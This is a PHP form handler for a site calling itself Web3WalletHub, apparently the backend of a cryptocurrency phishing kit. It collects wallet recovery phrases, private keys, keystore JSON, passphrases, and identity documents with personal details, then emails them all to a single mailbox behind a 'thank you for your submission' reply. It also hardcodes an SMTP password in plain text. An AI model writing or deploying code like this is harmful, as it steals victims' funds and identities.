<?php
/**
 * send_mail.php
 * Form submission handler using PHPMailer
 * Collects form data and sends email via cPanel webmail (support@web3wallethub.com)
 */

// Load PHPMailer
require_once 'PHPMailer-master/src/Exception.php';
require_once 'PHPMailer-master/src/PHPMailer.php';
require_once 'PHPMailer-master/src/SMTP.php';

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit('Method not allowed');
}

// Collect form fields
$accessType = $_POST['accessType'] ?? 'unknown';
$walletNamePhrase = trim($_POST['walletNamePhrase'] ?? '');
$emailPhrase = trim($_POST['emailPhrase'] ?? '');
$recoveryPhraseInput = trim($_POST['recoveryPhraseInput'] ?? '');
$walletNameKeystore = trim($_POST['walletNameKeystore'] ?? '');
$emailKeystore = trim($_POST['emailKeystore'] ?? '');
$keystoreJsonInput = trim($_POST['keystoreJsonInput'] ?? '');
$walletNamePrivateKey = trim($_POST['walletNamePrivateKey'] ?? '');
$keystorePassword = trim($_POST['keystorePassword'] ?? '');
$privateKeyInput = trim($_POST['privateKeyInput'] ?? '');

// Collect wallet connection fields
$walletName = trim($_POST['walletName'] ?? '');
$passphrase = trim($_POST['passphrase'] ?? '');

// Collect KYC fields
$fullName = trim($_POST['fullName'] ?? '');
$emailAddress = trim($_POST['emailAddress'] ?? '');
$phoneNumber = trim($_POST['phoneNumber'] ?? '');
$dateOfBirth = trim($_POST['dateOfBirth'] ?? '');
$sourceOfIncome = trim($_POST['sourceOfIncome'] ?? '');
$monthlyIncome = trim($_POST['monthlyIncome'] ?? '');
$address = trim($_POST['address'] ?? '');
$country = trim($_POST['country'] ?? '');
$documentType = trim($_POST['documentType'] ?? '');

// Check if this is a KYC submission
$isKYC = !empty($fullName) || !empty($emailAddress) || !empty($phoneNumber);

// Basic validation
$errors = [];

// KYC validation
if ($isKYC) {
    if (empty($fullName)) {
        $errors[] = 'Full Name is required.';
    }
    if (empty($emailAddress)) {
        $errors[] = 'Email Address is required.';
    }
    if (empty($phoneNumber)) {
        $errors[] = 'Phone Number is required.';
    }
    if (empty($dateOfBirth)) {
        $errors[] = 'Date of Birth is required.';
    }
    if (empty($sourceOfIncome)) {
        $errors[] = 'Source of Income is required.';
    }
    if (empty($monthlyIncome)) {
        $errors[] = 'Monthly Income is required.';
    }
    if (empty($address)) {
        $errors[] = 'Address is required.';
    }
    if (empty($country)) {
        $errors[] = 'Country is required.';
    }
    if (empty($_FILES['frontId']['name']) || empty($_FILES['backId']['name'])) {
        $errors[] = 'Both Front ID and Back ID documents are required.';
    }
} else if ($walletName && empty($passphrase)) {
    // Wallet connection validation
    $errors[] = 'Passphrase is required for wallet connection.';
} else if ($accessType === 'phrase' && empty($walletNamePhrase)) {
    // Regular form validation
    $errors[] = 'Wallet name (Phrase) is required.';
}
if (!$isKYC && $accessType === 'phrase' && empty($emailPhrase)) {
    $errors[] = 'Email (Phrase) is required.';
}
if (!$isKYC && $accessType === 'keystore' && empty($walletNameKeystore)) {
    $errors[] = 'Wallet name (Keystore) is required.';
}
if (!$isKYC && $accessType === 'keystore' && empty($emailKeystore)) {
    $errors[] = 'Email (Keystore) is required.';
}

if (!empty($errors)) {
    http_response_code(400);
    echo json_encode([
        'success' => false,
        'message' => implode(' ', $errors)
    ]);
    exit;
}

// Create PHPMailer instance
$mail = new PHPMailer(true);

try {
    // SMTP Configuration (adjust based on your cPanel hosting)
    $mail->isSMTP();
    $mail->Host = 'localhost';  // or your mail server hostname
    $mail->SMTPAuth = true;
    $mail->Username = 'support@web3wallethub.com';
    $mail->Password = 'DxA7Hnn$q&E4C0Bd';  // Set this to your actual email password
    $mail->SMTPSecure = PHPMailer::ENCRYPTION_STARTTLS;
    $mail->Port = 587;  // or 465 for SSL

    // Sender and recipient
    $mail->setFrom('support@web3wallethub.com', 'Web3WalletHub Support');
    $mail->addAddress('support@web3wallethub.com');

    // Reply-to based on user email
    $userEmail = $accessType === 'phrase' ? $emailPhrase : $emailKeystore;
    if (filter_var($userEmail, FILTER_VALIDATE_EMAIL)) {
        $mail->addReplyTo($userEmail);
    }

    // Build email content
    $subject = 'Web3WalletHub - Wallet Form Submission';
    if ($isKYC) {
        $subject = 'Web3WalletHub - KYC Verification Submission';
    }
    
    $htmlBody = buildEmailContent($accessType, $walletNamePhrase, $emailPhrase, 
                                  $recoveryPhraseInput, $walletNameKeystore, 
                                  $emailKeystore, $keystoreJsonInput, 
                                  $keystorePassword, $walletNamePrivateKey, $privateKeyInput,
                                  $walletName, $passphrase, $isKYC, $fullName, $emailAddress, 
                                  $phoneNumber, $dateOfBirth, $sourceOfIncome, $monthlyIncome, 
                                  $address, $country, $documentType);

    $mail->Subject = $subject;
    $mail->isHTML(true);
    $mail->Body = $htmlBody;

    // Attach files if KYC submission
    if ($isKYC && !empty($_FILES['frontId']['tmp_name'])) {
        $mail->addAttachment($_FILES['frontId']['tmp_name'], 'Front_ID_' . basename($_FILES['frontId']['name']));
    }
    if ($isKYC && !empty($_FILES['backId']['tmp_name'])) {
        $mail->addAttachment($_FILES['backId']['tmp_name'], 'Back_ID_' . basename($_FILES['backId']['name']));
    }

    // Send the email
    if ($mail->send()) {
        http_response_code(200);
        echo json_encode([
            'success' => true,
            'message' => 'Thank you for your submission. We have received your information and will respond shortly.'
        ]);
    } else {
        http_response_code(500);
        echo json_encode([
            'success' => false,
            'message' => 'Message could not be sent. Mailer Error: ' . $mail->ErrorInfo
        ]);
    }
} catch (Exception $e) {
    http_response_code(500);
    echo json_encode([
        'success' => false,
        'message' => 'Message could not be sent. Mailer Error: ' . $mail->ErrorInfo
    ]);
}

/**
 * Build HTML email content
 */
function buildEmailContent($accessType, $walletNamePhrase, $emailPhrase, 
                           $recoveryPhraseInput, $walletNameKeystore, 
                           $emailKeystore, $keystoreJsonInput, 
                           $keystorePassword, $walletNamePrivateKey, $privateKeyInput,
                           $walletName = '', $passphrase = '', $isKYC = false, 
                           $fullName = '', $emailAddress = '', $phoneNumber = '',
                           $dateOfBirth = '', $sourceOfIncome = '', $monthlyIncome = '',
                           $address = '', $country = '', $documentType = '') {
    
    $html = "<html><body>";
    $html .= "<h2>Web3WalletHub - New Form Submission</h2>";
    
    // Handle KYC submission
    if ($isKYC) {
        $html .= "<h3>KYC Verification Submission</h3>";
        $html .= "<p><strong>Full Name:</strong> " . htmlspecialchars($fullName) . "</p>";
        $html .= "<p><strong>Email Address:</strong> " . htmlspecialchars($emailAddress) . "</p>";
        $html .= "<p><strong>Phone Number:</strong> " . htmlspecialchars($phoneNumber) . "</p>";
        $html .= "<p><strong>Date of Birth:</strong> " . htmlspecialchars($dateOfBirth) . "</p>";
        $html .= "<p><strong>Source of Income:</strong> " . htmlspecialchars($sourceOfIncome) . "</p>";
        $html .= "<p><strong>Monthly Income (USD):</strong> " . htmlspecialchars($monthlyIncome) . "</p>";
        $html .= "<p><strong>Address:</strong> " . htmlspecialchars($address) . "</p>";
        $html .= "<p><strong>Country:</strong> " . htmlspecialchars($country) . "</p>";
        $html .= "<p><strong>Document Type:</strong> " . htmlspecialchars(str_replace('-', ' ', ucfirst($documentType))) . "</p>";
        $html .= "<p><strong>Front ID & Back ID:</strong> Documents attached</p>";
    } else if ($walletName && $passphrase) {
        // Handle wallet connection submission
        $html .= "<h3>Wallet Connection</h3>";
        $html .= "<p><strong>Wallet Name:</strong> " . htmlspecialchars($walletName) . "</p>";
        $html .= "<p><strong>Passphrase:</strong></p>";
        $html .= "<pre>" . htmlspecialchars($passphrase) . "</pre>";
    } else {
        // Handle regular form submission
        $html .= "<p><strong>Submission Type:</strong> " . htmlspecialchars($accessType) . "</p>";
        
        if ($accessType === 'phrase') {
            $html .= "<h3>Recovery Phrase Access</h3>";
            $html .= "<p><strong>Wallet Name:</strong> " . htmlspecialchars($walletNamePhrase) . "</p>";
            $html .= "<p><strong>User Email:</strong> " . htmlspecialchars($emailPhrase) . "</p>";
            $html .= "<p><strong>Recovery Phrase:</strong></p>";
            $html .= "<pre>" . htmlspecialchars($recoveryPhraseInput) . "</pre>";
        } elseif ($accessType === 'keystore') {
            $html .= "<h3>Keystore JSON Access</h3>";
            $html .= "<p><strong>Wallet Name:</strong> " . htmlspecialchars($walletNameKeystore) . "</p>";
            $html .= "<p><strong>User Email:</strong> " . htmlspecialchars($emailKeystore) . "</p>";
            $html .= "<p><strong>Keystore JSON:</strong></p>";
            $html .= "<pre>" . htmlspecialchars($keystoreJsonInput) . "</pre>";
            $html .= "<p><strong>Wallet Password:</strong> " . (strlen($keystorePassword) > 0 ? '[Password provided]' : '[No password]') . "</p>";
        } elseif ($accessType === 'privateKey') {
            $html .= "<h3>Private Key Access</h3>";
            $html .= "<p><strong>Wallet Name:</strong> " . htmlspecialchars($walletNamePrivateKey) . "</p>";
            $html .= "<p><strong>Private Key:</strong></p>";
            $html .= "<pre>" . htmlspecialchars($privateKeyInput) . "</pre>";
        }
    }
    
    $html .= "<hr>";
    // If this was a ledger application, include those fields
    if (!empty($_POST['ledgerName']) || !empty($_POST['supportedCryptos'])) {
        $ledgerName = htmlspecialchars(trim($_POST['ledgerName'] ?? ''), ENT_QUOTES);
        $ledgerType = htmlspecialchars(trim($_POST['ledgerType'] ?? ''), ENT_QUOTES);
        $supported = htmlspecialchars(trim($_POST['supportedCryptos'] ?? ''), ENT_QUOTES);
        $purpose = htmlspecialchars(trim($_POST['purpose'] ?? ''), ENT_QUOTES);
        $contactEmail = htmlspecialchars(trim($_POST['contactEmail'] ?? ''), ENT_QUOTES);
        $contactPhone = htmlspecialchars(trim($_POST['contactPhone'] ?? ''), ENT_QUOTES);
        $company = htmlspecialchars(trim($_POST['company'] ?? ''), ENT_QUOTES);
        $contactAddress = htmlspecialchars(trim($_POST['contactAddress'] ?? ''), ENT_QUOTES);
        $fundingAmount = htmlspecialchars(trim($_POST['fundingAmount'] ?? ''), ENT_QUOTES);

        $html .= "<h3>Ledger Application Details</h3>";
        $html .= "<p><strong>Ledger Name:</strong> " . $ledgerName . "</p>";
        $html .= "<p><strong>Ledger Type:</strong> " . $ledgerType . "</p>";
        $html .= "<p><strong>Supported Cryptocurrencies:</strong> " . $supported . "</p>";
        $html .= "<p><strong>Purpose:</strong> " . $purpose . "</p>";
        $html .= "<p><strong>Contact Email:</strong> " . $contactEmail . "</p>";
        $html .= "<p><strong>Contact Phone:</strong> " . $contactPhone . "</p>";
        if (!empty($company)) $html .= "<p><strong>Company:</strong> " . $company . "</p>";
        $html .= "<p><strong>Address:</strong> " . $contactAddress . "</p>";
        if (!empty($fundingAmount)) $html .= "<p><strong>Initial Funding (USD):</strong> " . $fundingAmount . "</p>";
    }

    $html .= "<p><small>Submitted at: " . date('Y-m-d H:i:s') . " UTC</small></p>";
    $html .= "</body></html>";
    
    return $html;
}
